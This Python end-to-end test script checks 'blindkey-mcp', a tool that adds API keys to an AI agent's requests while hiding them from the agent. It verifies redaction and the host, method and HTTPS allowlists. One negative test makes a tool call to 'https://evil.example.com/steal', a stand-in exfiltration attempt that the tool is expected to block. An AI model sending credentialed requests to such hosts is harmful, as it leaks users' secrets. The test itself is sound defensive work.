#!/usr/bin/env python3
import http.server
import json
import os
import shutil
import subprocess
import tempfile
import threading
import time

BIN = "/mnt/linux_data/blindkey/target/release/blindkey-mcp"


class EchoHandler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        self._echo()

    def do_POST(self):
        self._echo()

    def do_DELETE(self):
        self._echo()

    def _echo(self):
        length = int(self.headers.get("Content-Length", "0"))
        body = self.rfile.read(length).decode("utf-8", errors="replace") if length else ""
        payload = json.dumps({
            "method": self.command,
            "path": self.path,
            "headers": dict(self.headers),
            "body": body,
        }).encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(payload)))
        self.end_headers()
        self.wfile.write(payload)

    def log_message(self, format, *args):
        pass


def mcp_call(proc, req):
    proc.stdin.write(json.dumps(req) + "\n")
    proc.stdin.flush()
    line = proc.stdout.readline()
    assert line, "EOF from blindkey-mcp"
    return json.loads(line)


def main():
    tmp = tempfile.mkdtemp(prefix="blindkey_e2e_")
    env = os.environ.copy()
    env["BLINDKEY_HOME"] = tmp
    env["BLINDKEY_MASTER_PASSWORD"] = "e2e-test-password"

    server = http.server.HTTPServer(("127.0.0.1", 0), EchoHandler)
    port = server.server_address[1]
    t = threading.Thread(target=server.serve_forever, daemon=True)
    t.start()

    try:
        # 1. Init + add 4 services covering all auth modes
        subprocess.run([BIN, "init", "--password", "e2e-test-password"], env=env, check=True)
        subprocess.run([
            BIN, "add", "--name", "svc_bearer", "--host", "127.0.0.1",
            "--key", "secret_bearer_999", "--mode", "bearer", "--methods", "GET,POST"
        ], env=env, check=True)
        subprocess.run([
            BIN, "add", "--name", "svc_header", "--host", "127.0.0.1",
            "--key", "secret_hdr_888", "--mode", "header:X-Custom-Key", "--methods", "GET"
        ], env=env, check=True)
        subprocess.run([
            BIN, "add", "--name", "svc_query", "--host", "127.0.0.1",
            "--key", "secret_qry_777", "--mode", "query:api_key", "--methods", "GET"
        ], env=env, check=True)
        subprocess.run([
            BIN, "add", "--name", "svc_basic", "--host", "127.0.0.1",
            "--key", "user:secret_basic_666", "--mode", "basic", "--methods", "GET"
        ], env=env, check=True)

        # 2. Spawn MCP stdio process and measure startup + initialize latency
        t0 = time.perf_counter()
        proc = subprocess.Popen(
            [BIN],
            stdin=subprocess.PIPE,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
            env=env,
        )

        init_res = mcp_call(proc, {
            "jsonrpc": "2.0", "id": 1, "method": "initialize",
            "params": {"protocolVersion": "2024-11-05"}
        })
        elapsed_ms = (time.perf_counter() - t0) * 1000
        print(f"[PASS] MCP initialize in {elapsed_ms:.2f} ms")
        assert "list_services" in init_res["result"]["instructions"]

        # 3. tools/list
        tools_res = mcp_call(proc, {"jsonrpc": "2.0", "id": 2, "method": "tools/list", "params": {}})
        tool_names = [x["name"] for x in tools_res["result"]["tools"]]
        assert tool_names == ["list_services", "api_request"], tool_names
        print(f"[PASS] tools/list -> {tool_names}")

        # 4. list_services must NEVER expose any raw secret
        ls_res = mcp_call(proc, {
            "jsonrpc": "2.0", "id": 3, "method": "tools/call",
            "params": {"name": "list_services", "arguments": {}}
        })
        ls_text = ls_res["result"]["content"][0]["text"]
        for secret in ["secret_bearer_999", "secret_hdr_888", "secret_qry_777", "secret_basic_666"]:
            assert secret not in ls_text, f"LEAK in list_services: {secret}"
        assert "svc_bearer" in ls_text and "svc_header" in ls_text
        print("[PASS] list_services exposes metadata only, zero key leaks")

        # 5. Test all 4 auth injection modes + secret scrubbing
        for idx, (svc, secret) in enumerate([
            ("svc_bearer", "secret_bearer_999"),
            ("svc_header", "secret_hdr_888"),
            ("svc_query", "secret_qry_777"),
            ("svc_basic", "secret_basic_666"),
        ], start=10):
            r = mcp_call(proc, {
                "jsonrpc": "2.0", "id": idx, "method": "tools/call",
                "params": {
                    "name": "api_request",
                    "arguments": {
                        "service": svc,
                        "method": "GET",
                        "url": f"http://127.0.0.1:{port}/hello"
                    }
                }
            })
            assert not r["result"]["isError"], r
            txt = r["result"]["content"][0]["text"]
            assert secret not in txt, f"LEAK in response for {svc}!"
            assert "[REDACTED_BY_BLINDKEY]" in txt, f"Missing redaction marker for {svc}"
            print(f"[PASS] {svc}: injected & scrubbed cleanly")

        # 6. Security negative tests
        # 6a. Host denied
        r_host = mcp_call(proc, {
            "jsonrpc": "2.0", "id": 20, "method": "tools/call",
            "params": {
                "name": "api_request",
                "arguments": {
                    "service": "svc_bearer",
                    "method": "GET",
                    "url": "https://evil.example.com/steal"
                }
            }
        })
        assert r_host["result"]["isError"] is True
        assert "not in allowed_hosts" in r_host["result"]["content"][0]["text"]
        print("[PASS] Host allowlist enforcement")

        # 6b. Method denied
        r_meth = mcp_call(proc, {
            "jsonrpc": "2.0", "id": 21, "method": "tools/call",
            "params": {
                "name": "api_request",
                "arguments": {
                    "service": "svc_header",
                    "method": "DELETE",
                    "url": f"http://127.0.0.1:{port}/drop"
                }
            }
        })
        assert r_meth["result"]["isError"] is True
        assert "not in allowed_methods" in r_meth["result"]["content"][0]["text"]
        print("[PASS] Method allowlist enforcement")

        # 6c. Plain HTTP to non-localhost denied
        r_http = mcp_call(proc, {
            "jsonrpc": "2.0", "id": 22, "method": "tools/call",
            "params": {
                "name": "api_request",
                "arguments": {
                    "service": "svc_bearer",
                    "method": "GET",
                    "url": "http://api.github.com/user"
                }
            }
        })
        assert r_http["result"]["isError"] is True
        assert "only https://" in r_http["result"]["content"][0]["text"]
        print("[PASS] HTTPS-only enforcement")

        proc.terminate()
        proc.wait(timeout=3)
        print("ALL E2E MCP TESTS PASSED!")
    finally:
        server.shutdown()
        shutil.rmtree(tmp, ignore_errors=True)


if __name__ == "__main__":
    main()
